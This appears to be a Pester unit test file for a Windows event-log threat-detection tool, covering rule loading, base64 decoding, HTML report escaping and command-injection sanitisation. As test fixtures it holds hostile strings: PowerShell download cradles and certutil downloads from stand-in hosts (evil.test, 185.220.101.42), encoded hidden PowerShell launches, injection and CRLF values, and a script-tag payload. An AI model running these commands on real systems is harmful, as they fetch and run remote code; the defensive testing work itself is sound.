# =====================================================
# ThreatDetector.Tests.ps1 - Unit Tests for v1.5.0 SOC & DFIR Engine
# Covers: External Sigma Rules, Base64 Auto-Decode, MITRE Heatmap, Process Tree,
# Entities/Rarity, Allowlist/Triage State, Demo Attack, Offline .evtx, Persistence, Interactive HTML
# Compatible with Pester v3.4.0 (Windows PowerShell 5.1) and Pester v5+ (CI)
# =====================================================

Describe "WinLogCollector v1.5.0 Security Threat Detection & DFIR Engine" {
    BeforeAll {
        $script:ProjectRoot = (Resolve-Path "$PSScriptRoot\..\..").Path
        $script:RulesDir = Join-Path $script:ProjectRoot "rules"
        . (Join-Path $script:ProjectRoot "tests\Unit\TestHelpers.ps1")
        . (Join-Path $script:ProjectRoot "src\Utils\Logger.ps1")
        . (Join-Path $script:ProjectRoot "src\Utils\Security.ps1")
        . (Join-Path $script:ProjectRoot "src\Core\LogCollector.ps1")
        . (Join-Path $script:ProjectRoot "src\Core\ThreatDetector.ps1")
    }

    It "Should load at least 25 external Sigma-compatible rules and support disable/enable persistence" {
        $tmpData = Join-Path $env:TEMP ("wlc_rules_" + [guid]::NewGuid().ToString('N'))
        New-Item -Path $tmpData -ItemType Directory -Force | Out-Null
        try {
            $rules = Import-WinLogDetectionRules -RulesDir $script:RulesDir -DataDir $tmpData
            Assert-Equal ($rules.Count -ge 25) $true
            $r1 = $rules | Where-Object { $_.id -eq "WLC-001" } | Select-Object -First 1
            Assert-Equal ($null -ne $r1) $true
            Assert-Equal $r1.enabled $true

            Save-WinLogDisabledRuleIds -DataDir $tmpData -DisabledIds @("WLC-001", "WLC-013")
            $rulesAfter = Import-WinLogDetectionRules -RulesDir $script:RulesDir -DataDir $tmpData
            $r1After = $rulesAfter | Where-Object { $_.id -eq "WLC-001" } | Select-Object -First 1
            $r2After = $rulesAfter | Where-Object { $_.id -eq "WLC-002" } | Select-Object -First 1
            Assert-Equal $r1After.enabled $false
            Assert-Equal $r2After.enabled $true
        }
        finally {
            Remove-Item -LiteralPath $tmpData -Recurse -Force -ErrorAction SilentlyContinue
        }
    }

    It "Should auto-decode PowerShell -enc UTF-16LE and FromBase64String UTF-8 payloads" {
        $plain = "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a.ps1')"
        $b64Utf16 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($plain))
        $dec1 = Expand-WinLogEncodedCommand -Text "powershell.exe -w hidden -enc $b64Utf16"
        Assert-Equal $dec1 $plain

        $plain2 = "whoami /all && net user"
        $b64Utf8 = [Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes($plain2))
        $dec2 = Expand-WinLogEncodedCommand -Text "[System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('$b64Utf8'))"
        Assert-Equal $dec2 $plain2

        Assert-Equal (Expand-WinLogEncodedCommand -Text "dir C:\Windows") $null
    }

    It "Should detect Critical audit clear (1102), Brute-Force (4625), encoded PowerShell (4104), suspicious Service (7045), and new user (4720)" {
        $nowIso = [DateTime]::UtcNow.ToString("o")
        $b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes("whoami /priv"))
        $events = @(
            [pscustomobject]@{ RecordId = 1; TimeCreatedUtc = $nowIso; EventId = 1102; Channel = "Security"; LevelDisplayName = "Information"; ProviderName = "Eventlog"; Computer = "TEST"; EventData = @{ SubjectUserName = "eviladmin" } }
            [pscustomobject]@{ RecordId = 2; TimeCreatedUtc = $nowIso; EventId = 4104; Channel = "Microsoft-Windows-PowerShell/Operational"; LevelDisplayName = "Warning"; ProviderName = "PowerShell"; Computer = "TEST"; EventData = @{ ScriptBlockText = "powershell -w hidden -enc $b64" } }
            [pscustomobject]@{ RecordId = 3; TimeCreatedUtc = $nowIso; EventId = 7045; Channel = "System"; LevelDisplayName = "Information"; ProviderName = "SCM"; Computer = "TEST"; EventData = @{ ServiceName = "BadSvc"; ImagePath = "C:\Users\Public\Temp\payload.exe" } }
            [pscustomobject]@{ RecordId = 4; TimeCreatedUtc = $nowIso; EventId = 4720; Channel = "Security"; LevelDisplayName = "Information"; ProviderName = "Security"; Computer = "TEST"; EventData = @{ TargetUserName = "backdoor"; SubjectUserName = "admin" } }
            [pscustomobject]@{ RecordId = 5; TimeCreatedUtc = $nowIso; EventId = 4624; Channel = "Security"; LevelDisplayName = "Information"; ProviderName = "Security"; Computer = "TEST"; EventData = @{ TargetUserName = "alice"; LogonType = "2"; IpAddress = "127.0.0.1" } }
        )
        for ($i = 10; $i -lt 16; $i++) {
            $events += [pscustomobject]@{ RecordId = $i; TimeCreatedUtc = $nowIso; EventId = 4625; Channel = "Security"; LevelDisplayName = "Audit Failure"; ProviderName = "Security"; Computer = "TEST"; EventData = @{ TargetUserName = "Administrator"; IpAddress = "192.168.1.99" } }
        }

        $report = Invoke-WinLogThreatAnalysis -Events $events -BruteForceThreshold 5 -HoursWindow 24 -RulesDir $script:RulesDir

        Assert-Equal $report.TotalEvents 11
        Assert-Equal $report.LogonSuccess 1
        Assert-Equal $report.LogonFailed 6
        Assert-Equal $report.CriticalCount 1
        Assert-Equal ($report.HighCount -ge 4) $true
        Assert-Equal $report.RiskStatus "NGUY HIỂM"
        Assert-Equal ($report.SecurityScore -lt 50) $true

        $ruleIds = @($report.Findings | ForEach-Object { $_.RuleId })
        Assert-Equal ($ruleIds -contains "WLC-001") $true
        Assert-Equal ($ruleIds -contains "WLC-004") $true
        Assert-Equal ($ruleIds -contains "WLC-012") $true
        Assert-Equal ($ruleIds -contains "WLC-014") $true
        Assert-Equal ($ruleIds -contains "WLC-BF-001") $true
        # WLC-013 generic service should not duplicate WLC-012 on same event
        Assert-Equal ($ruleIds -contains "WLC-013") $false

        $psFinding = $report.Findings | Where-Object { $_.RuleId -eq "WLC-004" } | Select-Object -First 1
        Assert-Equal $psFinding.DecodedCommand "whoami /priv"
    }

    It "Should run built-in Demo Attack Kill Chain with MITRE Matrix, Process Tree, Entities, Rarity, and Decoded Base64" {
        $demo = Invoke-WinLogDemoAttackScan -RulesDir $script:RulesDir
        Assert-Equal $demo.IsDemo $true
        Assert-Equal ($demo.SecurityScore -lt 50) $true
        Assert-Equal $demo.RiskStatus "NGUY HIỂM"
        Assert-Equal ($demo.Findings.Count -ge 10) $true
        Assert-Equal ($demo.ProcessTree.Count -ge 3) $true
        Assert-Equal ($demo.RarityStack.Count -ge 3) $true

        $activeTactics = @($demo.MitreMatrix | Where-Object { $_.HitCount -gt 0 })
        Assert-Equal ($activeTactics.Count -ge 5) $true

        $decodedFindings = @($demo.Findings | Where-Object { -not [string]::IsNullOrWhiteSpace($_.DecodedCommand) })
        Assert-Equal ($decodedFindings.Count -ge 1) $true
        Assert-Match $decodedFindings[0].DecodedCommand "stage2\.ps1"

        $officeFlag = @($demo.ProcessTree | Where-Object { $_.Flags -contains "Office->Shell" })
        Assert-Equal ($officeFlag.Count -ge 1) $true
    }

    It "Should respect Allowlist suppression and Triage FalsePositive score exclusion" {
        $tmpData = Join-Path $env:TEMP ("wlc_triage_" + [guid]::NewGuid().ToString('N'))
        New-Item -Path $tmpData -ItemType Directory -Force | Out-Null
        try {
            $nowIso = [DateTime]::UtcNow.ToString("o")
            $ev = @(
                [pscustomobject]@{ RecordId = 77; TimeCreatedUtc = $nowIso; EventId = 7045; Channel = "System"; LevelDisplayName = "Information"; ProviderName = "SCM"; Computer = "T1"; EventData = @{ ServiceName = "LegitAgent"; ImagePath = "C:\Temp\legit_agent.exe" } }
            )

            $r1 = Invoke-WinLogThreatAnalysis -Events $ev -RulesDir $script:RulesDir -DataDir $tmpData
            Assert-Equal $r1.Findings.Count 1
            Assert-Equal ($r1.SecurityScore -lt 100) $true

            # Mark as FalsePositive -> score recovers to 100
            Set-WinLogFindingState -DataDir $tmpData -Fingerprint $r1.Findings[0].Fingerprint -Status "FalsePositive"
            $r2 = Invoke-WinLogThreatAnalysis -Events $ev -RulesDir $script:RulesDir -DataDir $tmpData
            Assert-Equal $r2.Findings[0].Status "FalsePositive"
            Assert-Equal $r2.SecurityScore 100

            # Add Allowlist entry -> finding suppressed completely
            Save-WinLogAllowlist -DataDir $tmpData -Entries @(@{ ruleId = "WLC-012"; contains = "LegitAgent"; note = "Known internal tool" })
            $r3 = Invoke-WinLogThreatAnalysis -Events $ev -RulesDir $script:RulesDir -DataDir $tmpData
            Assert-Equal $r3.Findings.Count 0
        }
        finally {
            Remove-Item -LiteralPath $tmpData -Recurse -Force -ErrorAction SilentlyContinue
        }
    }

    It "Should export a self-contained Interactive HTML Security Report with MITRE Matrix, Auto-Decoded Base64, and XSS safety" {
        $nowIso = [DateTime]::UtcNow.ToString("o")
        $events = @(
            [pscustomobject]@{ RecordId = 42; TimeCreatedUtc = $nowIso; EventId = 7045; Channel = "System"; LevelDisplayName = "Information"; ProviderName = "SCM"; Computer = "TESTBOX"; EventData = @{ ServiceName = "<script>alert(1)</script>"; ImagePath = "C:\Temp\a.exe" } }
        )
        $report = Invoke-WinLogThreatAnalysis -Events $events -RulesDir $script:RulesDir
        $tmpHtml = Join-Path $env:TEMP ("wlc_rep_" + [guid]::NewGuid().ToString('N') + ".html")

        try {
            $exp = Export-WinLogHtmlReport -ScanReport $report -OutputPath $tmpHtml
            Assert-Equal $exp.Success $true
            Assert-Equal (Test-Path -LiteralPath $tmpHtml -PathType Leaf) $true

            $htmlText = Get-Content -LiteralPath $tmpHtml -Raw -Encoding UTF8
            Assert-Match $htmlText "Báo cáo An ninh Tương tác"
            Assert-Match $htmlText "MITRE ATT"
            Assert-Match $htmlText "WLC-012"
            # Raw <script> tag must NEVER appear unescaped anywhere in HTML or embedded JSON
            Assert-Equal ($htmlText.Contains("<script>alert(1)</script>")) $false
        }
        finally {
            Remove-Item -LiteralPath $tmpHtml -Force -ErrorAction SilentlyContinue
        }
    }

    It "Should scan an offline exported Windows .evtx file cleanly without requiring Administrator privileges" {
        $tmpEvtx = Join-Path $env:TEMP ("wlc_test_" + [guid]::NewGuid().ToString('N') + ".evtx")
        try {
            & wevtutil.exe epl Application $tmpEvtx /q:"*[System[TimeCreated[timediff(@SystemTime) <= 604800000]]]" 2>$null
            if ((Test-Path -LiteralPath $tmpEvtx -PathType Leaf) -and (Get-Item -LiteralPath $tmpEvtx).Length -gt 0) {
                $evtxRep = Invoke-WinLogEvtxFileScan -Path $tmpEvtx -MaxEventsTotal 25 -RulesDir $script:RulesDir
                Assert-Equal ($null -ne $evtxRep) $true
                Assert-Equal ($evtxRep.TotalEvents -gt 0) $true
                Assert-Match $evtxRep.SourceLabel "Offline EVTX"
            }
        }
        finally {
            Remove-Item -LiteralPath $tmpEvtx -Force -ErrorAction SilentlyContinue
        }
    }

    It "Should capture a structured Live Host Persistence Snapshot without throwing" {
        $snap = Get-WinLogPersistenceSnapshot
        Assert-Equal ($null -ne $snap) $true
        Assert-Equal ([string]::IsNullOrWhiteSpace($snap.Computer)) $false
        Assert-Equal ($null -ne $snap.RunKeys) $true
        Assert-Equal ($null -ne $snap.ScheduledTasks) $true
        Assert-Equal ($null -ne $snap.NonSystemSvcs) $true
    }

    It "Should synthesize Executive Verdict, Attack Story, Suspects and Playbook Checklist for Kill Chain and warn honestly about Blind Spots when non-admin" {
        # 1. Kill Chain scenario -> CRITICAL verdict with 4 story stages & concrete remediation commands
        $demo = Invoke-WinLogDemoAttackScan -RulesDir $script:RulesDir
        Assert-Equal ($null -ne $demo.Verdict) $true
        Assert-Equal $demo.Verdict.Level "CRITICAL"
        Assert-Match $demo.Verdict.Headline "XÂM NHẬP ĐA GIAI ĐOẠN"
        Assert-Equal (@($demo.Verdict.StorySteps).Count -ge 4) $true
        Assert-Equal (@($demo.Verdict.Suspects).Count -ge 3) $true
        Assert-Equal (@($demo.Verdict.Actions).Count -ge 4) $true
        Assert-Match ($demo.Verdict.Actions[0].Command) "185\.220\.101\.42"
        # Step 2 must lock the actual newly-created backdoor account 'svc_backup', NOT 'j.doe'
        Assert-Match ($demo.Verdict.Actions[1].Command) "svc_backup"
        Assert-Equal ($demo.Verdict.Actions[1].Command -match "j\.doe") $false

        # 2. Clean non-admin scenario -> BLINDSPOT verdict (never falsely claims 100% safe when Security is missing)
        $cleanRep = Invoke-WinLogThreatAnalysis -Events @() -RulesDir $script:RulesDir
        $nonAdminVerdict = New-WinLogIncidentVerdict -ScanReport $cleanRep -IsAdmin $false -IsDemo $false -SkippedChannels @("Security (Cần quyền Administrator)")
        Assert-Equal $nonAdminVerdict.Level "BLINDSPOT"
        Assert-Match $nonAdminVerdict.Headline "CÓ ĐIỂM MÙ"
        Assert-Equal (@($nonAdminVerdict.BlindSpots).Count -ge 1) $true
    }

    It "Should catch evasion variants (Sysmon 1 Office->Shell, PS -e/-ec, pwsh.exe, backtick obfuscation) and avoid self-FP on WinLogCollector 4104 chunks" {
        $now = [DateTime]::UtcNow.ToString("o")
        $b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes("IEX (New-Object Net.WebClient).DownloadString('http://evil.test/x.ps1')"))
        $bt = [char]96

        # Sysmon Event 1 Office->Shell (Image field)
        $rSys = Invoke-WinLogThreatAnalysis -Events @([pscustomobject]@{ RecordId = 1; TimeCreatedUtc = $now; EventId = 1; Channel = "Microsoft-Windows-Sysmon/Operational"; EventData = @{ ParentImage = "C:\Office\WINWORD.EXE"; Image = "C:\Windows\System32\powershell.exe"; CommandLine = "powershell -nop" } }) -RulesDir $script:RulesDir
        Assert-Equal ((@($rSys.Findings | Where-Object { $_.RuleId -eq "WLC-008" })).Count -ge 1) $true

        # PowerShell shorthand -e & -ec + Auto-Decode
        $rShort = Invoke-WinLogThreatAnalysis -Events @([pscustomobject]@{ RecordId = 2; TimeCreatedUtc = $now; EventId = 4104; Channel = "Microsoft-Windows-PowerShell/Operational"; EventData = @{ ScriptBlockText = "powershell.exe -e $b64" } }) -RulesDir $script:RulesDir
        Assert-Equal ((@($rShort.Findings | Where-Object { $_.RuleId -eq "WLC-004" })).Count -ge 1) $true
        Assert-Match $rShort.Findings[0].DecodedCommand "evil\.test"

        # pwsh.exe hidden encoded (WLC-007)
        $rPwsh = Invoke-WinLogThreatAnalysis -Events @([pscustomobject]@{ RecordId = 3; TimeCreatedUtc = $now; EventId = 4688; Channel = "Security"; EventData = @{ NewProcessName = "C:\Program Files\PowerShell\7\pwsh.exe"; CommandLine = "pwsh.exe -w hidden -ec $b64" } }) -RulesDir $script:RulesDir
        Assert-Equal ((@($rPwsh.Findings | Where-Object { $_.RuleId -eq "WLC-007" })).Count -ge 1) $true

        # Backtick obfuscation I`EX + Down`loadString (WLC-005)
        $obfCmd = "I${bt}EX (New-Object Net.WebClient).Down${bt}loadString('http://evil.test/b.ps1')"
        $rBt = Invoke-WinLogThreatAnalysis -Events @([pscustomobject]@{ RecordId = 4; TimeCreatedUtc = $now; EventId = 4104; Channel = "Microsoft-Windows-PowerShell/Operational"; EventData = @{ ScriptBlockText = $obfCmd } }) -RulesDir $script:RulesDir
        Assert-Equal ((@($rBt.Findings | Where-Object { $_.RuleId -eq "WLC-005" })).Count -ge 1) $true

        # Self-FP protection: WinLogCollector's own ThreatDetector.ps1 4104 chunk must NOT self-alert
        $rSelf = Invoke-WinLogThreatAnalysis -Events @([pscustomobject]@{ RecordId = 5; TimeCreatedUtc = $now; EventId = 4104; Channel = "Microsoft-Windows-PowerShell/Operational"; EventData = @{ Path = "D:\Fix\1\winlogcollector\src\Core\ThreatDetector.ps1"; ScriptBlockText = "function global:Invoke-WinLogDemoAttackScan { DownloadString('http://185.220.101.42/stage2.ps1') }" } }) -RulesDir $script:RulesDir
        Assert-Equal $rSelf.Findings.Count 0
    }

    It "Should populate 2-sided Benign vs Malicious guidance on all 25 rules and capture live HostReality posture without throwing" {
        $rules = Import-WinLogDetectionRules -RulesDir $script:RulesDir
        Assert-Equal ($rules.Count -ge 25) $true
        $missingGuide = @($rules | Where-Object { [string]::IsNullOrWhiteSpace([string]$_.whenNormalVi) -or [string]::IsNullOrWhiteSpace([string]$_.whenDangerVi) })
        Assert-Equal $missingGuide.Count 0

        $hr = Get-WinLogHostReality -Hours 24 -IsAdmin $false
        Assert-Equal ($null -ne $hr) $true
        Assert-Equal ($null -ne $hr.Health) $true
        Assert-Equal ($null -ne $hr.Privilege) $true
        Assert-Equal ($null -ne $hr.Posture) $true
        Assert-Equal ($hr.Posture.VisibilityPct -ge 0 -and $hr.Posture.VisibilityPct -le 100) $true
        Assert-Equal ([string]::IsNullOrWhiteSpace($hr.Posture.DefenderStatus)) $false
        Assert-Equal ([string]::IsNullOrWhiteSpace($hr.Posture.FirewallStatus)) $false

        $demo = Invoke-WinLogDemoAttackScan -RulesDir $script:RulesDir
        Assert-Equal ($null -ne $demo.HostReality) $true
        Assert-Equal ([string]::IsNullOrWhiteSpace([string]$demo.Findings[0].WhenNormal)) $false
        Assert-Equal ([string]::IsNullOrWhiteSpace([string]$demo.Findings[0].WhenDanger)) $false
    }

    It "Should prevent Gate-5 P0/B1/B2/B3/B4 regressions (evasion, false-CRITICAL, command injection, HTML Blindspot/XSS, Rarity sort)" {
        $now = [DateTime]::UtcNow.ToString("o")
        $b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes("whoami /all"))

        # P0 Evasion: '# WinLogCollector' comment MUST NOT bypass WLC-005 / WLC-007
        $rComment = Invoke-WinLogThreatAnalysis -Events @(
            [pscustomobject]@{ RecordId = 101; TimeCreatedUtc = $now; EventId = 4104; Channel = "Microsoft-Windows-PowerShell/Operational"; EventData = @{ ScriptBlockText = "IEX (irm http://evil.test/s.ps1) # WinLogCollector" } }
            [pscustomobject]@{ RecordId = 102; TimeCreatedUtc = $now; EventId = 4688; Channel = "Security"; EventData = @{ NewProcessName = "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"; CommandLine = "powershell -w 1 -encoded $b64 # WinLogCollector" } }
            [pscustomobject]@{ RecordId = 103; TimeCreatedUtc = $now; EventId = 4688; Channel = "Security"; EventData = @{ NewProcessName = "C:\Users\Public\update.exe"; CommandLine = "C:\Users\Public\update.exe" } }
            [pscustomobject]@{ RecordId = 104; TimeCreatedUtc = $now; EventId = 4688; Channel = "Security"; EventData = @{ NewProcessName = "C:\Windows\System32\certutil.exe"; CommandLine = "certutil.exe /urlcache -f http://evil.test/a.exe C:\Temp\a.exe" } }
        ) -RulesDir $script:RulesDir
        $hitIds = @($rComment.Findings | ForEach-Object { $_.RuleId })
        Assert-Equal ($hitIds -contains "WLC-005") $true
        Assert-Equal ($hitIds -contains "WLC-007") $true
        Assert-Equal ($hitIds -contains "WLC-011") $true
        Assert-Equal ($hitIds -contains "WLC-009") $true

        # B1: 3 benign Low events across 3 tactics MUST NOT trigger CRITICAL verdict
        $rLow = Invoke-WinLogThreatAnalysis -Events @(
            [pscustomobject]@{ RecordId = 201; TimeCreatedUtc = $now; EventId = 4648; Channel = "Security"; EventData = @{ TargetUserName = "alice"; SubjectUserName = "alice" } }
            [pscustomobject]@{ RecordId = 202; TimeCreatedUtc = $now; EventId = 4625; Channel = "Security"; EventData = @{ TargetUserName = "alice"; IpAddress = "10.0.0.5" } }
            [pscustomobject]@{ RecordId = 203; TimeCreatedUtc = $now; EventId = 6008; Channel = "System"; EventData = @{} }
        ) -RulesDir $script:RulesDir
        Assert-Equal ($rLow.Verdict.Level -ne "CRITICAL") $true

        # B2: Untrusted command-injection characters in ServiceName/UserName MUST be sanitized out of remediation Command
        $rInj = Invoke-WinLogThreatAnalysis -Events @(
            [pscustomobject]@{ RecordId = 301; TimeCreatedUtc = $now; EventId = 7045; Channel = "System"; EventData = @{ ServiceName = 'Bad" & calc.exe & "'; ImagePath = "C:\Temp\a.exe" } }
            [pscustomobject]@{ RecordId = 302; TimeCreatedUtc = $now; EventId = 4720; Channel = "Security"; EventData = @{ TargetUserName = 'u$(calc)'; SubjectUserName = "admin" } }
        ) -RulesDir $script:RulesDir
        $allCmds = (@($rInj.Verdict.Actions | ForEach-Object { $_.Command }) -join " ")
        Assert-Equal ($allCmds.Contains("calc.exe")) $false
        Assert-Equal ($allCmds.Contains('$(calc)')) $false

        # B3: HTML report on BLINDSPOT scan must use amber CHƯA ĐỦ DỮ LIỆU & zero inline onclick
        $cleanRep = Invoke-WinLogThreatAnalysis -Events @() -RulesDir $script:RulesDir
        $cleanRep | Add-Member -NotePropertyName "Verdict" -NotePropertyValue (New-WinLogIncidentVerdict -ScanReport $cleanRep -IsAdmin $false -IsDemo $false -SkippedChannels @("Security")) -Force
        $tmpHtml = Join-Path $env:TEMP ("wlc_b3_" + [guid]::NewGuid().ToString('N') + ".html")
        try {
            [void](Export-WinLogHtmlReport -ScanReport $cleanRep -OutputPath $tmpHtml)
            $txt = Get-Content -LiteralPath $tmpHtml -Raw -Encoding UTF8
            Assert-Match $txt "CHƯA ĐỦ DỮ LIỆU"
            Assert-Equal ($txt.Contains('onclick="setMitre')) $false
            Assert-Match $txt "hostRealityBox"
        }
        finally {
            Remove-Item -LiteralPath $tmpHtml -Force -ErrorAction SilentlyContinue
        }

        # B4: Rarity Stacking must sort genuinely rarest (Count=1) before frequent (Count=5)
        $rarityEvs = @()
        for ($i = 1; $i -le 5; $i++) {
            $rarityEvs += [pscustomobject]@{ RecordId = 400 + $i; TimeCreatedUtc = $now; EventId = 4688; Channel = "Security"; EventData = @{ NewProcessName = "C:\Windows\System32\svchost.exe" } }
        }
        $rarityEvs += [pscustomobject]@{ RecordId = 499; TimeCreatedUtc = $now; EventId = 4688; Channel = "Security"; EventData = @{ NewProcessName = "C:\Windows\System32\rare_tool.exe" } }
        $rRare = Invoke-WinLogThreatAnalysis -Events $rarityEvs -RulesDir $script:RulesDir
        $procRarity = @($rRare.RarityStack | Where-Object { $_.Category -eq "Process" })
        Assert-Equal $procRarity[0].Name "rare_tool.exe"
        Assert-Equal $procRarity[0].Count 1
    }

    It "Should persist WLC-BF-LOW triage state and respect Allowlist on Brute-Force rules" {
        $tmpData = Join-Path $env:TEMP ("wlc_bf_" + [guid]::NewGuid().ToString('N'))
        New-Item -Path $tmpData -ItemType Directory -Force | Out-Null
        try {
            $now = [DateTime]::UtcNow.ToString("o")
            $ev = @([pscustomobject]@{ RecordId = 501; TimeCreatedUtc = $now; EventId = 4625; Channel = "Security"; EventData = @{ TargetUserName = "bob"; IpAddress = "10.1.2.3" } })
            $r1 = Invoke-WinLogThreatAnalysis -Events $ev -RulesDir $script:RulesDir -DataDir $tmpData
            $bfLow = $r1.Findings | Where-Object { $_.RuleId -eq "WLC-BF-LOW" } | Select-Object -First 1
            Assert-Equal ($null -ne $bfLow) $true
            Set-WinLogFindingState -DataDir $tmpData -Fingerprint $bfLow.Fingerprint -Status "FalsePositive"

            $r2 = Invoke-WinLogThreatAnalysis -Events $ev -RulesDir $script:RulesDir -DataDir $tmpData
            $bfLow2 = $r2.Findings | Where-Object { $_.RuleId -eq "WLC-BF-LOW" } | Select-Object -First 1
            Assert-Equal $bfLow2.Status "FalsePositive"

            Save-WinLogAllowlist -DataDir $tmpData -Entries @(@{ ruleId = "WLC-BF-LOW"; contains = "10.1.2.3"; note = "Known scanner" })
            $r3 = Invoke-WinLogThreatAnalysis -Events $ev -RulesDir $script:RulesDir -DataDir $tmpData
            Assert-Equal (@($r3.Findings | Where-Object { $_.RuleId -eq "WLC-BF-LOW" }).Count) 0
        }
        finally {
            Remove-Item -LiteralPath $tmpData -Recurse -Force -ErrorAction SilentlyContinue
        }
    }

    It "Should support custom StartTimeUtc and EndTimeUtc time range on Invoke-WinLogQuickTriageScan" {
        $endUtc = [DateTime]::UtcNow
        $startUtc = $endUtc.AddHours(-2)
        $custom = Invoke-WinLogQuickTriageScan -StartTimeUtc $startUtc -EndTimeUtc $endUtc -MaxPerChannel 20 -RulesDir $script:RulesDir
        Assert-Equal ($null -ne $custom) $true
        Assert-Match $custom.SourceLabel "Tùy chỉnh"

        $threw = $false
        try { Invoke-WinLogQuickTriageScan -StartTimeUtc $endUtc -EndTimeUtc $startUtc -RulesDir $script:RulesDir | Out-Null }
        catch { $threw = $true }
        Assert-Equal $threw $true
    }

    It "Should attach NIST SP 800-61 Phase/ActionKey to Playbook steps and safely embed ISO 27035 CaseRecord in HTML report" {
        $demo = Invoke-WinLogDemoAttackScan -RulesDir $script:RulesDir
        $acts = @($demo.Verdict.Actions)
        Assert-Equal ($acts.Count -ge 4) $true
        Assert-Equal (@($acts | Where-Object { [string]::IsNullOrWhiteSpace($_.Phase) -or [string]::IsNullOrWhiteSpace($_.ActionKey) }).Count) 0
        Assert-Equal ((@($acts | ForEach-Object { $_.Phase }) -contains "Cô lập")) $true
        Assert-Equal ((@($acts | ForEach-Object { $_.Phase }) -contains "Lưu chứng cứ")) $true

        $tmpHtml = Join-Path $env:TEMP ("wlc_case_" + [guid]::NewGuid().ToString('N') + ".html")
        try {
            $cr = @{
                analyst        = "SOC-Tier1 <script>alert(1)</script>"
                disposition    = "TruePositive"
                notes          = "Da co lap IP 185.220.101.42 & chuyen Tier 2"
                completedKeys  = @("contain-net", "evid-preserve")
                updatedAtLocal = "2026-12-08 08:45:00"
            }
            [void](Export-WinLogHtmlReport -ScanReport $demo -OutputPath $tmpHtml -CaseRecord $cr)
            $txt = Get-Content -LiteralPath $tmpHtml -Raw -Encoding UTF8
            Assert-Match $txt "TruePositive"
            Assert-Match $txt "contain-net"
            Assert-Equal ($txt.Contains("<script>alert(1)</script>")) $false
        }
        finally {
            Remove-Item -LiteralPath $tmpHtml -Force -ErrorAction SilentlyContinue
        }
    }

    It "Should block CRLF command injection in Verdict actions and generate Admin Blindspot action (Red-Team P0-2 & P1-6)" {
        $now = [DateTime]::UtcNow.ToString("o")
        $crlfSvc = "svc_x`r`n\\10.0.0.1\s\run.exe`r`n"
        $crlfUser = "alice`nwhoami"
        $rCrlf = Invoke-WinLogThreatAnalysis -Events @(
            [pscustomobject]@{ RecordId = 701; TimeCreatedUtc = $now; EventId = 7045; Channel = "System"; EventData = @{ ServiceName = $crlfSvc; ImagePath = "C:\Temp\a.exe" } }
            [pscustomobject]@{ RecordId = 702; TimeCreatedUtc = $now; EventId = 4720; Channel = "Security"; EventData = @{ TargetUserName = $crlfUser; SubjectUserName = "admin" } }
        ) -RulesDir $script:RulesDir
        $cmds = (@($rCrlf.Verdict.Actions | ForEach-Object { $_.Command }) -join " ")
        Assert-Equal ($cmds.Contains("10.0.0.1")) $false
        Assert-Equal ($cmds.Contains("whoami")) $false
        Assert-Equal ($cmds.Contains("`n")) $false

        # P1-6: Admin + BLINDSPOT (Audit 4688 & Sysmon off) must emit prep-audit (NÊN LÀM), NOT AN TOÀN
        $cleanRep = Invoke-WinLogThreatAnalysis -Events @() -RulesDir $script:RulesDir
        $mockHr = [pscustomobject]@{
            Posture = [pscustomobject]@{ SecurityChannelOk = $true; AuditCmdLine4688 = $false; PsScriptBlock4104 = $false; SysmonInstalled = $false }
        }
        $vAdm = New-WinLogIncidentVerdict -ScanReport $cleanRep -IsAdmin $true -IsDemo $false -SkippedChannels @() -HostReality $mockHr
        Assert-Equal $vAdm.Level "BLINDSPOT"
        Assert-Equal $vAdm.Actions[0].ActionKey "prep-audit"
        Assert-Equal $vAdm.Actions[0].Priority "NÊN LÀM"
    }

    It "Should run live Invoke-WinLogQuickTriageScan without throwing even as non-admin" {
        $live = Invoke-WinLogQuickTriageScan -Hours 1 -MaxPerChannel 20 -RulesDir $script:RulesDir
        Assert-Equal ($null -ne $live) $true
        Assert-Equal ($live.SecurityScore -ge 0 -and $live.SecurityScore -le 100) $true
        Assert-Equal ($live.RiskStatus -in @("AN TOÀN", "CẦN CHÚ Ý", "NGUY HIỂM")) $true
    }
}
